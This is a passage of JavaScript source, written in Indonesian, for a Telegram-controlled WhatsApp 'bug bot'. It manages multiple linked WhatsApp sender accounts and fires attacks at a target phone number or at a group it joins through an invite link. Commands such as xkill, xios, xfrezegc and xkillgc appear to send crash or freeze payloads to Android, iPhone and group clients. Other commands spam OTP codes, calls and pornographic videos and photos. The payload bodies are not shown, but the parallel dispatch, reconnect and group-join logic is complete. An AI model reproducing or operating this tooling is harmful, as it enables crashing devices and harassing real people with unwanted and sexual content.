  } catch (error) {
    const errText = String(error?.message || error)
    if (errText === 'WA_MODULE_RELOADED') return false
    if (error?.code === 'BAILEYS_LOAD_ERROR' || errText.startsWith('BAILEYS_BELUM_TERINSTALL')) {
      rt.reconnectAttempts.delete(key)
      console.warn(
        `[WA SENDER AUTO RECONNECT] owner=${ownerId} phone=${phone} DITUNDA (Baileys belum termuat): ${errText}`
      )
      return false
    }

    console.warn(
      `[WA SENDER AUTO RECONNECT] owner=${ownerId} phone=${phone} FAIL: ${errText}`
    )

    const fresh = findDevice(ownerId, phone) || { ownerId, phone, active: true, paired: true }
    const queued = scheduleReconnect(fresh, 'startup-error')
    if (!queued) {
      await autoDeleteDeadSender(ownerId, phone, {
        isPermanent: false,
        code: 0,
        errorText: errText,
        attempts: MAX_RECONNECT_ATTEMPTS,
        sendNotification: true
      }).catch(() => {})
    }
    return false
  }
}

async function ensureOwnerSendersStarted(ownerId, reason = 'userbot-ready-reconnect') {
  const id = Number(ownerId || 0)
  if (!Number.isSafeInteger(id) || id <= 0) return

  const devices = discoverSavedSenders(id)
  if (!devices.length) return

  for (const row of devices) {
    await ensureSenderStarted(row, reason)
    await sleep(Math.max(250, Number(process.env.WA_STARTUP_STAGGER_MS || 800)))
  }
}

function maskPhone(phone = '') {
  const digits = String(phone || '').replace(/\D/g, '')
  if (!digits) return '-'
  if (digits.length <= 7) return digits
  return `${digits.slice(0, 3)}••••${digits.slice(-4)}`
}

async function sendRichSafe(ctx, html, options = {}) {
  captureManager(ctx)
  if (ctx?.rich?.reply) {
    try {
      return await ctx.rich.reply(html, {
        forcePremium: true,
        ...options
      })
    } catch {}
  }
  try {
    return await ctx.msg.replyText(
      String(html)
        .replace(/<tg-emoji[^>]*>/gi, '')
        .replace(/<\/tg-emoji>/gi, '')
        .replace(/<[^>]+>/g, '')
    )
  } catch {}
}

function bugTypeLabel(mode = '') {
  const key = String(mode || '').toLowerCase()
  if (key === 'killgc') return String(TYPE_BUGS.xkillgc || 'UNKNOWN')
  return String(TYPE_BUGS?.[key] || 'UNKNOWN')
}

function normalizeFeatureKey(mode = '') {
  const key = String(mode || '').trim().toLowerCase().replace(/^[^a-z0-9]+/, '')
  if (!key) return ''
  if (key === 'killgc') return 'xkillgc'
  if (key === 'otpspam') return 'spamotp'
  return key in FEATURE_ACTIVE ? key : ''
}

let featureDefaultsSynced = false

function syncFeatureDefaultsWithAccessStore(forceReset = false) {
  if (featureDefaultsSynced && !forceReset) return
  featureDefaultsSynced = true
  try {
    const rt = runtime()
    rt.accessCache = null
    rt.accessCacheMtime = 0
    if (!(rt.featureOverrides instanceof Map)) {
      rt.featureOverrides = new Map()
    }
    if (forceReset) {
      rt.featureOverrides.clear()
    }

    const store = readAccessStore()
    const cleanFeatures = {}
    const cleanDefaults = {}
    for (const [key, codeVal] of Object.entries(FEATURE_ACTIVE)) {
      const boolVal = codeVal === true
      cleanFeatures[key] = boolVal
      cleanDefaults[key] = boolVal
    }

    store.features = cleanFeatures
    store.featureDefaults = cleanDefaults
    writeAccessStore(store)
  } catch (error) {
    console.warn(`[WA FEATURE SYNC] ${error?.message || error}`)
  }
}

function isFeatureActive(mode = '') {
  syncFeatureDefaultsWithAccessStore(false)
  const normalizedKey = normalizeFeatureKey(mode)
  if (!normalizedKey) return true

  const rt = runtime()
  if (rt.featureOverrides instanceof Map && rt.featureOverrides.has(normalizedKey)) {
    return rt.featureOverrides.get(normalizedKey) === true
  }

  return FEATURE_ACTIVE[normalizedKey] === true
}

function setFeatureActive(mode = '', active = true) {
  const normalizedKey = normalizeFeatureKey(mode)
  if (!normalizedKey) return null

  const boolVal = Boolean(active)
  const rt = runtime()
  if (!(rt.featureOverrides instanceof Map)) {
    rt.featureOverrides = new Map()
  }
  rt.featureOverrides.set(normalizedKey, boolVal)

  const store = readAccessStore()
  if (!store.features || typeof store.features !== 'object') {
    store.features = {}
  }
  store.features[normalizedKey] = boolVal
  writeAccessStore(store)
  return normalizedKey
}

function featureMaintenanceHtml(ctx, mode = '') {
  const name = String(mode || '').toUpperCase()
  const cmdName = String(mode || '').toLowerCase()
  return `
<h1>${pe(ctx, 'alert')} ${esc(name)} • MAINTENANCE</h1>
<p>${pe(ctx, 'thought')} Fitur ini sedang dalam tahap maintenance dan sementara belum bisa digunakan.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'sender')} Fitur</th><td><code>${esc(ctx.prefix)}${esc(cmdName)}</code></td></tr>
<tr><th>${pe(ctx, 'info')} Type Bugs</th><td><b>${esc(bugTypeLabel(cmdName))}</b></td></tr>
<tr><th>${pe(ctx, 'offline')} Status</th><td><b>⚠ SEDANG MAINTENANCE</b></td></tr>
</table>
${richFooter(ctx)}`.trim()
}

function isSockAlive(sock) {
  if (!sock) return false
  return Boolean(
    sock.user ||
    sock.ws?.isOpen === true ||
    sock.ws?.readyState === 1 ||
    sock.ws?.socket?.readyState === 1
  )
}

function isRowOnline(row) {
  return Boolean(row?.state === 'open' && isSockAlive(row?.sock))
}

function activeSenderRows(ownerId) {
  const id = Number(ownerId || 0)
  if (!id) return []

  const rt = runtime()
  const rows = []
  const deadRows = []

  for (const row of rt.sockets.values()) {
    if (Number(row?.ownerId) !== id) continue
    if (isRowOnline(row)) {
      rows.push(row)
    } else if (row?.state === 'open' && !isSockAlive(row?.sock)) {
      deadRows.push(row)
    }
  }

  // Jika ada socket yang putus diam-diam (state masih open tapi ws mati),
  // segera tutup dan picu siklus auto-reconnect 5x.
  for (const dead of deadRows) {
    const k = deviceKey(dead.ownerId, dead.phone)
    closeSocket(k, { expectedRow: dead, reason: 'SILENT_SOCK_DEAD' })
      .then(() => {
        const fresh = findDevice(dead.ownerId, dead.phone)
        if (fresh && fresh.active !== false && fresh.status !== 'deleting') {
          scheduleReconnect(fresh, 'silent-sock-dead', dead.notifyCtx || null, null, { fast: true })
        }
      })
      .catch(() => {})
  }

  return rows.sort((a, b) => String(a.phone).localeCompare(String(b.phone)))
}

function rotatedActiveSenders(ownerId) {
  const rows = activeSenderRows(ownerId)
  if (!rows.length) return []

  const rt = runtime()
  const key = String(Number(ownerId))
  const start = Math.max(0, Number(rt.roundRobinCursor.get(key) || 0)) % rows.length
  rt.roundRobinCursor.set(key, (start + 1) % rows.length)

  return [
    ...rows.slice(start),
    ...rows.slice(0, start)
  ]
}

function hasPendingSenderReconnect(ownerId) {
  const id = Number(ownerId || 0)
  if (!id) return false
  const rt = runtime()
  const prefix = `${id}:`

  for (const key of rt.starts.keys()) {
    if (key.startsWith(prefix)) return true
  }
  for (const key of rt.reconnectTimers.keys()) {
    if (key.startsWith(prefix)) return true
  }
  for (const [key, row] of rt.sockets.entries()) {
    if (key.startsWith(prefix) && row?.state === 'connecting' && !row?.manualDelete) {
      return true
    }
  }
  return false
}

async function ensureAndWaitOnlineSenders(ownerId, notifyCtx = null) {
  const onlineNow = activeSenderRows(ownerId)
  if (onlineNow.length > 0) {
    return { rows: onlineNow, hadSavedDevices: true, waitedAndFailed: false, hadPendingReconnect: false }
  }

  const allSaved = ownerDevices(ownerId).filter(
    (d) => d?.active !== false && d?.status !== 'deleting'
  )
  const reconnectable = allSaved.filter((d) => d?.status !== 'conflict')

  if (!reconnectable.length) {
    return {
      rows: [],
      hadSavedDevices: allSaved.length > 0,
      waitedAndFailed: false,
      hadPendingReconnect: false
    }
  }

  const rt = runtime()
  let triggeredAny = false
  for (const dev of reconnectable) {
    const key = deviceKey(ownerId, dev.phone)
    if (notifyCtx) rt.reconnectNotifyCtx.set(key, notifyCtx)

    const live = rt.sockets.get(key)
    if (live && notifyCtx && !live.notifyCtx) {
      live.notifyCtx = notifyCtx
    }

    if (!rt.autoDeleting.has(key) && !rt.starts.has(key) && !rt.reconnectTimers.has(key)) {
      const current = rt.sockets.get(key)
      if (!current || current.state !== 'connecting') {
        triggeredAny = true
        ensureSenderStarted(dev, 'on-demand-reconnect').catch(() => {})
      }
    } else if (rt.starts.has(key) || rt.reconnectTimers.has(key)) {
      triggeredAny = true
    }
  }

  // Tunggu sampai minimal 1 sender berhasil online, atau seluruh percobaan reconnect (maks 5x) selesai gagal.
  const maxWaitMs = Math.max(60_000, MAX_RECONNECT_ATTEMPTS * (RECONNECT_MAX_MS + 15_000))
  const deadline = Date.now() + maxWaitMs

  while (Date.now() < deadline) {
    await sleep(500)
    const ready = activeSenderRows(ownerId)
    if (ready.length > 0) {
      return { rows: ready, hadSavedDevices: true, waitedAndFailed: false, hadPendingReconnect: triggeredAny }
    }
    if (!hasPendingSenderReconnect(ownerId)) {
      break
    }
  }

  return {
    rows: activeSenderRows(ownerId),
    hadSavedDevices: allSaved.length > 0,
    waitedAndFailed: true,
    hadPendingReconnect: triggeredAny
  }
}

const sockSendQueues = new WeakMap()

function enqueueSockOp(sock, taskFn) {
  if (isSockAborted(sock)) {
    return Promise.reject(new Error('PROSES_DIRISET'))
  }
  const prev = sockSendQueues.get(sock) || Promise.resolve()
  const next = prev.catch(() => {}).then(() => {
    if (isSockAborted(sock)) {
      throw new Error('PROSES_DIRISET')
    }
    return taskFn()
  })
  sockSendQueues.set(sock, next)
  next.finally(() => {
    if (sockSendQueues.get(sock) === next) {
      sockSendQueues.delete(sock)
    }
  })
  return next
}

function isFatalSocketError(err) {
  const code = String(err?.code || '')
  const msg = String(err?.message || err || '').toLowerCase()
  return (
    code === 'NO_SOCK' ||
    code === 'SOCK_OFFLINE' ||
    msg.includes('logged out') ||
    msg.includes('device_removed') ||
    msg.includes('forbidden')
  )
}

function isTransientCloseError(err) {
  const status = Number(err?.output?.statusCode ?? err?.statusCode ?? 0)
  const msg = String(err?.message || err || '').toLowerCase()
  return (
    status === 428 ||
    status === 408 ||
    status === 503 ||
    msg.includes('connection closed') ||
    msg.includes('precondition required') ||
    msg.includes('not open') ||
    msg.includes('stream errored') ||
    msg.includes('relay_timeout')
  )
}

async function sendViaSock(sock, target, content, timeoutMs = 45_000) {
  if (!sock) {
    const error = new Error('SENDER_SOCKET_TIDAK_TERSEDIA')
    error.code = 'NO_SOCK'
    throw error
  }

  if (!target) {
    const error = new Error('TARGET_TIDAK_VALID')
    error.code = 'INVALID_TARGET'
    throw error
  }

  if (!isSockAlive(sock)) {
    const error = new Error('SENDER_SOCKET_OFFLINE')
    error.code = 'SOCK_OFFLINE'
    throw error
  }

  return enqueueSockOp(sock, async () => {
    if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')
    if (!isSockAlive(sock)) {
      const error = new Error('SENDER_SOCKET_OFFLINE')
      error.code = 'SOCK_OFFLINE'
      throw error
    }

    let timer = null
    try {
      return await Promise.race([
        sock.sendMessage(target, content),
        new Promise((_, reject) => {
          timer = setTimeout(() => reject(new Error('SEND_TIMEOUT')), timeoutMs)
          timer.unref?.()
        })
      ])
    } finally {
      if (timer) clearTimeout(timer)
    }
  })
}

async function relayWithGuard(sock, target, message, options = {}, timeoutMs = 45_000) {
  if (!sock) {
    const error = new Error('SENDER_SOCKET_TIDAK_TERSEDIA')
    error.code = 'NO_SOCK'
    throw error
  }

  return enqueueSockOp(sock, async () => {
    let activeSock = sock
    let lastErr = null

    for (let attempt = 1; attempt <= 2; attempt++) {
      if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')

      if (!isSockAlive(activeSock)) {
        const recovered = await recoverClosedSock(activeSock)
        if (recovered) {
          activeSock = recovered
        } else {
          const error = new Error('SENDER_SOCKET_OFFLINE')
          error.code = 'SOCK_OFFLINE'
          throw error
        }
      }

      const mergedOptions = {
        useUserDevicesCache: true,
        ...options
      }

      let timer = null
      try {
        return await Promise.race([
          activeSock.relayMessage(target, message, mergedOptions),
          new Promise((_, reject) => {
            timer = setTimeout(() => reject(new Error('RELAY_TIMEOUT')), timeoutMs)
            timer.unref?.()
          })
        ])
      } catch (err) {
        lastErr = err
        if (err?.message === 'PROSES_DIRISET' || isSockAborted(sock)) {
          throw new Error('PROSES_DIRISET')
        }
        if (isFatalSocketError(err) || attempt >= 2) throw err

        if (isTransientCloseError(err)) {
          const recovered = await recoverClosedSock(activeSock)
          if (recovered) activeSock = recovered
        }
        await sleep(300)
      } finally {
        if (timer) clearTimeout(timer)
      }
    }
    throw lastErr || new Error('RELAY_FAILED')
  })
}

async function runWithActiveSock(ownerId, target, processFn) {
  const candidates = activeSenderRows(ownerId)

  if (!candidates.length) {
    const error = new Error('TIDAK_ADA_SENDER_ONLINE')
    error.code = 'NO_ACTIVE_SENDER'
    throw error
  }

  // Satu jobId bersama untuk seluruh sender pada eksekusi ini -> semua sender menembak
  // bersamaan (paralel) dan tetap anti-double (jika target sama di-hit ulang, semua
  // sender lama otomatis reset & mulai ulang dari awal).
  const rt = runtime()
  const sharedJobId = `${Date.now()}:${randomUUID()}`
  rt.jobGeneration.set(target, sharedJobId)

  try {
    const settled = await Promise.allSettled(
      candidates.map(async (row) => {
        const sock = row.sock
        rt.sockAborters.set(sock, () => rt.jobGeneration.get(target) !== sharedJobId)
        try {
          await prewarmTargetDevices(sock, target)
          const result = await processFn(sock, target)
          return {
            ...(result && typeof result === 'object' ? result : {}),
            senderPhone: String(row.phone),
            senderOwnerId: Number(row.ownerId)
          }
        } catch (error) {
          if (error?.message !== 'PROSES_DIRISET') {
            console.warn(
              `[WA PROCESS FAIL] owner=${ownerId} sender=${row?.phone || '-'}: ` +
              String(error?.message || error)
            )
          }
          throw error
        } finally {
          rt.sockAborters.delete(sock)
        }
      })
    )

    const fulfilled = settled.filter((r) => r.status === 'fulfilled').map((r) => r.value)
    if (fulfilled.length > 0) {
      return {
        ...fulfilled[0],
        senderPhones: fulfilled.map((x) => x.senderPhone),
        successCount: fulfilled.length,
        totalSenders: candidates.length
      }
    }

    const rejectedReasons = settled
      .filter((r) => r.status === 'rejected')
      .map((r) => r.reason)

    if (rejectedReasons.some((e) => e?.message === 'PROSES_DIRISET')) {
      throw new Error('PROSES_DIRISET')
    }

    const lastError = rejectedReasons.at(-1) || null
    const error = new Error(
      `SEMUA_SENDER_GAGAL${lastError?.message ? `: ${lastError.message}` : ''}`
    )
    error.code = 'ALL_SENDERS_FAILED'
    error.cause = lastError
    throw error
  } finally {
    if (rt.jobGeneration.get(target) === sharedJobId) {
      rt.jobGeneration.delete(target)
    }
    try { global.gc?.() } catch {}
  }
}

function targetFromArgs(rawArgs = '') {
  const phone = normalizePhone(rawArgs)
  if (!phone) return null

  return {
    phone,
    jid: `${phone}@s.whatsapp.net`
  }
}

function activeSenderStatusHtml(ctx, ownerId, mode = '') {
  const rows = activeSenderRows(ownerId)
  const saved = ownerDevices(ownerId)
  const featName = mode ? String(mode).toUpperCase() : 'FITUR INI'

  if (!rows.length) {
    const kondisiText = saved.length > 0
      ? `<b>✕ SEMUA SENDER OFFLINE (${saved.length} TERSIMPAN)</b>`
      : '<b>✕ BELUM ADA SENDER TERDAFTAR</b>'

    return `
<h1>${pe(ctx, 'offline')} SENDER TIDAK TERSEDIA</h1>
<p>${pe(ctx, 'alert')} Fitur <b>${esc(featName)}</b> membutuhkan minimal <b>1 Sender WhatsApp Online</b> untuk mengirim ke target.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'sender')} Fitur</th><td><code>${esc(ctx.prefix)}${esc(String(mode || 'bugmenu').toLowerCase())}</code></td></tr>
<tr><th>${pe(ctx, 'status')} Status Sender</th><td>${kondisiText}</td></tr>
<tr><th>${pe(ctx, 'pair')} Solusi</th><td>Tambahkan / tautkan sender via <code>${esc(ctx.prefix)}addsender 628xxxxxxxxxx</code></td></tr>
</table>
${richFooter(ctx)}`.trim()
  }

  return `
<h1>${pe(ctx, 'online')} SENDER SIAP</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'sender')} Online</th><td><b>${rows.length} SENDER</b></td></tr>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>✓ ONLINE</b></td></tr>
</table>
${richFooter(ctx)}`.trim()
}

// ============================================================
// FIX JOIN GROUP: CEK MEMBER TERLEBIH DAHULU AGAR ANTI KONFLIK
// ============================================================
async function joinGroupWithSock(sock, inviteCode) {
  if (!sock) {
    const error = new Error('SOCK_TIDAK_DITEMUKAN')
    error.code = 'NO_SOCK'
    throw error
  }

  let groupJid = ''

  try {
    const inviteInfo = await sock.groupGetInviteInfo(inviteCode)
    if (!inviteInfo || !inviteInfo.id) {
      const errExp = new Error('Link expired / tidak valid.')
      errExp.code = 'GROUP_LINK_EXPIRED'
      throw errExp
    }
    groupJid = inviteInfo.id

    let isAlreadyMember = false
    try {
      await sock.groupMetadata(groupJid)
      isAlreadyMember = true
    } catch {
      isAlreadyMember = false
    }

    if (!isAlreadyMember) {
      console.log(`[WA GROUP BUG] Belum join grup ${groupJid}, mengeksekusi join...`)
      try {
        await sock.groupAcceptInvite(inviteCode)
      } catch (joinErr) {
        const jm = String(joinErr?.message || '').toLowerCase()
        if (!jm.includes('already') && !jm.includes('participant') && !jm.includes('409')) {
          throw joinErr
        }
      }
    } else {
      console.log(`[WA GROUP BUG] Sender SUDAH member di grup ${groupJid}, proses join di-skip.`)
    }
  } catch (e) {
    const err = String(e?.message || '').toLowerCase()
    if (
      err.includes('forbidden') ||
      err.includes('401') ||
      err.includes('403') ||
      err.includes('not-authorized')
    ) {
      const denied = new Error('Gagal masuk grup!\n\nPenyebab:\nGrup PRIVATE / perlu approval admin.')
      denied.code = 'GROUP_JOIN_DENIED'
      throw denied
    }
    const unknownErr = new Error(`Gagal memproses grup: ${e?.message || 'Unknown error'}`)
    unknownErr.code = 'GROUP_PROCESS_FAILED'
    throw unknownErr
  }

  if (!groupJid || !String(groupJid).includes('@g.us')) {
    const error = new Error('groupJid tidak valid.')
    error.code = 'GROUP_JID_INVALID'
    throw error
  }

  return String(groupJid)
}

function parseGroupInviteLink(value = '') {
  const raw = String(value || '').trim()

  const match = raw.match(
    /^https:\/\/chat\.whatsapp\.com\/([A-Za-z0-9_-]+)(?:\?.*)?$/i
  )

  if (!match?.[1]) return null

  return {
    link: raw,
    code: match[1]
  }
}

function shortGroupLink(link = '') {
  const parsed = parseGroupInviteLink(link)
  if (!parsed) return '-'

  const code = parsed.code
  const masked = code.length > 10
    ? `${code.slice(0, 5)}••••${code.slice(-4)}`
    : code

  return `chat.whatsapp.com/${masked}`
}

async function runOneGroupSender(ownerId, inviteLink, groupProcessFn) {
  const candidates = activeSenderRows(ownerId)

  if (!candidates.length) {
    const error = new Error('TIDAK_ADA_SENDER_ONLINE')
    error.code = 'NO_ACTIVE_SENDER'
    throw error
  }

  const parsed = parseGroupInviteLink(inviteLink)
  if (!parsed) throw new Error('LINK_GROUP_TIDAK_VALID')

  const rt = runtime()
  const linkKey = `group-link:${parsed.code}`
  const sharedJobId = `${Date.now()}:${randomUUID()}`
  rt.jobGeneration.set(linkKey, sharedJobId)
  const resolvedGroupJids = new Set()

  try {
    const settled = await Promise.allSettled(
      candidates.map(async (row) => {
        const sock = row.sock
        rt.sockAborters.set(sock, () => rt.jobGeneration.get(linkKey) !== sharedJobId)
        try {
          if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')
          const groupJid = await joinGroupWithSock(sock, parsed.code)
          if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')

          resolvedGroupJids.add(groupJid)
          rt.jobGeneration.set(groupJid, sharedJobId)
          rt.sockAborters.set(
            sock,
            () =>
              rt.jobGeneration.get(linkKey) !== sharedJobId ||
              rt.jobGeneration.get(groupJid) !== sharedJobId
          )

          await groupProcessFn(sock, groupJid)
          return groupJid
        } catch (error) {
          if (error?.message !== 'PROSES_DIRISET') {
            console.warn(
              `[WA GROUP BUG] sender=${row?.phone || '-'} error: ${String(error?.message || error)}`
            )
          }
          throw error
        } finally {
          rt.sockAborters.delete(sock)
        }
      })
    )

    const fulfilled = settled.filter((r) => r.status === 'fulfilled').map((r) => r.value)
    if (fulfilled.length > 0) {
      return fulfilled[0]
    }

    const rejectedReasons = settled
      .filter((r) => r.status === 'rejected')
      .map((r) => r.reason)

    if (rejectedReasons.some((e) => e?.message === 'PROSES_DIRISET')) {
      throw new Error('PROSES_DIRISET')
    }

    const lastError = rejectedReasons.at(-1) || null
    const error = new Error(
      `${lastError?.message ? lastError.message : 'SEMUA_SENDER_GROUP_GAGAL'}`
    )
    error.code = lastError?.code || 'GROUP_ALL_SENDERS_FAILED'
    throw error
  } finally {
    if (rt.jobGeneration.get(linkKey) === sharedJobId) {
      rt.jobGeneration.delete(linkKey)
    }
    for (const gid of resolvedGroupJids) {
      if (rt.jobGeneration.get(gid) === sharedJobId) {
        rt.jobGeneration.delete(gid)
      }
    }
    try { global.gc?.() } catch {}
  }
}

function groupSuccessHtml(ctx, mode, inviteLink) {
  return `
<h1>${pe(ctx, 'success')} ${String(mode).toUpperCase()} • BUGS</h1>
<p>${pe(ctx, 'clover')} Permintaan bug group berhasil dikirim.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Group</th><td><code>${esc(shortGroupLink(inviteLink))}</code></td></tr>
<tr><th>${pe(ctx, 'info')} Type Bugs</th><td><b>${esc(bugTypeLabel(mode))}</b></td></tr>
<tr><th>${pe(ctx, 'online')} Status</th><td><b>✓ Succesfully Send Bugs</b></td></tr>
</table>
${richFooter(ctx)}`.trim()
}

function getGroupProcessFn(mode = 'xkillgc') {
  switch (String(mode).toLowerCase()) {
    case 'xbanindo':
      return xbanindo
    case 'xfrezegc':
      return xfrezegc
    case 'xfcgc':
      return xfcgc
    case 'xblankgc':
      return xblankgc
    case 'xkillgc':
    case 'killgc':
    default:
      return xkillgc
  }
}

async function runGroupFeature(ctx, mode = 'xkillgc') {
  captureManager(ctx)
  const ownerId = ownerIdFrom(ctx)
  if (!ownerId) return

  if (!isFeatureActive(mode)) {
    return sendRichSafe(ctx, featureMaintenanceHtml(ctx, mode), {
      title: `${String(mode).toUpperCase()} • Maintenance`,
      description: 'Fitur sedang maintenance.'
    })
  }

  const parsed = parseGroupInviteLink(ctx.rawArgs || '')

  if (!parsed) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'title')} ${String(mode).toUpperCase()}</h1>
<p>${pe(ctx, 'info')} Masukkan link undangan grup WhatsApp.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Format</th><td><code>${esc(ctx.prefix)}${esc(mode)} https://chat.whatsapp.com/xxxx</code></td></tr>
<tr><th>${pe(ctx, 'info')} Type Bugs</th><td><b>${esc(bugTypeLabel(mode))}</b></td></tr>
</table>
${richFooter(ctx)}`, {
      title: String(mode).toUpperCase(),
      description: 'Masukkan link undangan grup WhatsApp.'
    })
  }

  const readiness = await ensureAndWaitOnlineSenders(ownerId, ctx)
  if (!readiness.rows.length) {
    return sendRichSafe(
      ctx,
      activeSenderStatusHtml(ctx, ownerId, mode),
      {
        title: 'WhatsApp Sender Tidak Tersedia',
        description: `Fitur ${String(mode).toUpperCase()} membutuhkan sender WhatsApp yang online.`
      }
    )
  }

  await sendRichSafe(
    ctx,
    groupSuccessHtml(ctx, mode, parsed.link),
    {
      title: `${String(mode).toUpperCase()} • Succesfully Send Bugs`,
      description: 'Succesfully Send Bugs'
    }
  )

  try {
    const processFn = getGroupProcessFn(mode)
    const result = await runOneGroupSender(
      ownerId,
      parsed.link,
      processFn
    )

    console.log(
      `[WA ${String(mode).toUpperCase()} DONE] group=${result} status=SUCCESS`
    )
    return true
  } catch (error) {
    if (error.message === 'PROSES_DIRISET') {
      console.log(`[WA ${String(mode).toUpperCase()}] Proses lama di-reset otomatis karena ada request baru ke grup yang sama.`)
      return
    }

    const note = String(error?.message || error)

    console.warn(
      `[WA ${String(mode).toUpperCase()} DONE] status=FAIL error=${note}`
    )

    return sendRichSafe(
      ctx,
      `
<h1>${pe(ctx, 'offline')} ${String(mode).toUpperCase()} • GAGAL</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Group</th><td><code>${esc(shortGroupLink(parsed.link))}</code></td></tr>
<tr><th>${pe(ctx, 'info')} Type Bugs</th><td><b>${esc(bugTypeLabel(mode))}</b></td></tr>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>✕ GAGAL</b></td></tr>
</table>
<details open>
<summary>${pe(ctx, 'info')} KETERANGAN</summary>
<p>${esc(note)}</p>
</details>
${richFooter(ctx)}`,
      {
        title: `${String(mode).toUpperCase()} • Gagal`,
        description: note
      }
    )
  }
}

function normalSuccessHtml(ctx, mode, target) {
  return `
<h1>${pe(ctx, 'success')} ${String(mode).toUpperCase()} • BUGS</h1>
<p>${pe(ctx, 'clover')} Permintaan bug berhasil dikirim ke target.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Target</th><td><code>${esc(target.phone)}</code></td></tr>
<tr><th>${pe(ctx, 'info')} Type Bugs</th><td><b>${esc(bugTypeLabel(mode))}</b></td></tr>
<tr><th>${pe(ctx, 'online')} Status</th><td><b>✓ Succesfully Send Bugs</b></td></tr>
</table>
${richFooter(ctx)}`.trim()
}

function getSenderProcessFn(mode = 'xbugs') {
  switch (String(mode).toLowerCase()) {
    case 'xynerx':
      return xynerx
    case 'xoya':
      return xoya
    case 'xzeus':
      return xzeus
    case 'xkill':
      return xkill
    case 'qexon':
      return qexon
    case 'xios':
      return xios
    case 'xkilios':
      return xkilios
    case 'xbruce':
      return xbruce
    case 'spamcall':
      return spamcall
    case 'spamdesah':
      return spamdesah
    case 'spamvidbokep':
      return spamvidbokep
    case 'spamfotbokep':
      return spamfotbokep
    case 'xbugs':
    default:
      return xbugs
  }
}

async function runSenderFeature(ctx, mode = 'xbugs') {
  captureManager(ctx)
  const ownerId = ownerIdFrom(ctx)
  if (!ownerId) return

  if (!isFeatureActive(mode)) {
    return sendRichSafe(ctx, featureMaintenanceHtml(ctx, mode), {
      title: `${String(mode).toUpperCase()} • Maintenance`,
      description: 'Fitur sedang maintenance.'
    })
  }

  const target = targetFromArgs(ctx.rawArgs || '')

  if (!target) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'title')} ${String(mode).toUpperCase()}</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Format</th><td><code>${esc(ctx.prefix)}${esc(mode)} 628xxxxxxxxxx</code></td></tr>
<tr><th>${pe(ctx, 'info')} Type Bugs</th><td><b>${esc(bugTypeLabel(mode))}</b></td></tr>
</table>
${richFooter(ctx)}`, {
      title: String(mode).toUpperCase(),
      description: 'Masukkan nomor WhatsApp tujuan.'
    })
  }

  const readiness = await ensureAndWaitOnlineSenders(ownerId, ctx)
  if (!readiness.rows.length) {
    return sendRichSafe(ctx, activeSenderStatusHtml(ctx, ownerId, mode), {
      title: 'WhatsApp Sender Tidak Tersedia',
      description: `Fitur ${String(mode).toUpperCase()} membutuhkan sender WhatsApp yang online.`
    })
  }

  await sendRichSafe(
    ctx,
    normalSuccessHtml(ctx, mode, target),
    {
      title: `${String(mode).toUpperCase()} • Succesfully Send Bugs`,
      description: 'Succesfully Send Bugs'
    }
  )

  try {
    const processFn = getSenderProcessFn(mode)

    await runWithActiveSock(
      ownerId,
      target.jid,
      processFn
    )

    console.log(
      `[WA ${String(mode).toUpperCase()} DONE] ` +
      `target=${target.phone} status=SUCCESS`
    )
    return true
  } catch (error) {
    if (error.message === 'PROSES_DIRISET') {
      console.log(`[WA ${String(mode).toUpperCase()}] Proses lama di-reset otomatis karena ada request baru untuk ${target.phone}`)
      return
    }

    console.warn(
      `[WA ${String(mode).toUpperCase()} DONE] ` +
      `target=${target.phone} status=FAIL error=${String(error?.message || error)}`
    )

    return sendRichSafe(
      ctx,
      `
<h1>${pe(ctx, 'offline')} ${String(mode).toUpperCase()} • GAGAL</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Target</th><td><code>${esc(target.phone)}</code></td></tr>
<tr><th>${pe(ctx, 'info')} Type Bugs</th><td><b>${esc(bugTypeLabel(mode))}</b></td></tr>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>✕ GAGAL</b></td></tr>
</table>
<details open>
<summary>${pe(ctx, 'info')} KETERANGAN</summary>
<p>${esc(error?.message || error)}</p>
</details>
${richFooter(ctx)}`,
      {
        title: `${String(mode).toUpperCase()} • Gagal`,
        description: 'Proses belum berhasil.'
      }
    )
  }
}

// ============================================================
// COMMAND HANDLERS TELEGRAM
// ============================================================
// Android Commands
async function cmdXynerx(ctx) {
  return runSenderFeature(ctx, 'xynerx')
}

async function cmdXoya(ctx) {
  return runSenderFeature(ctx, 'xoya')
}

async function cmdXzeus(ctx) {
  return runSenderFeature(ctx, 'xzeus')
}

async function cmdXbugs(ctx) {
  return runSenderFeature(ctx, 'xbugs')
}

async function cmdXkill(ctx) {
  return runSenderFeature(ctx, 'xkill')
}

// iPhone Commands
async function cmdQexon(ctx) {
  return runSenderFeature(ctx, 'qexon')
}

async function cmdXios(ctx) {
  return runSenderFeature(ctx, 'xios')
}

async function cmdXkilios(ctx) {
  return runSenderFeature(ctx, 'xkilios')
}

async function cmdXbruce(ctx) {
  return runSenderFeature(ctx, 'xbruce')
}

// Group Commands
async function cmdXkillgc(ctx) {
  return runGroupFeature(ctx, 'xkillgc')
}

async function cmdXbanindo(ctx) {
  return runGroupFeature(ctx, 'xbanindo')
}

async function cmdXfrezegc(ctx) {
  return runGroupFeature(ctx, 'xfrezegc')
}

async function cmdXfcgc(ctx) {
  return runGroupFeature(ctx, 'xfcgc')
}

async function cmdXblankgc(ctx) {
  return runGroupFeature(ctx, 'xblankgc')
}

// Spammer Commands
async function cmdSpamOtp(ctx) {
  return runSpamOtpFeature(ctx)
}

async function cmdSpamCall(ctx) {
  return runSenderFeature(ctx, 'spamcall')
}

async function cmdSpamDesah(ctx) {
  return runSenderFeature(ctx, 'spamdesah')
}

async function cmdSpamVidBokep(ctx) {
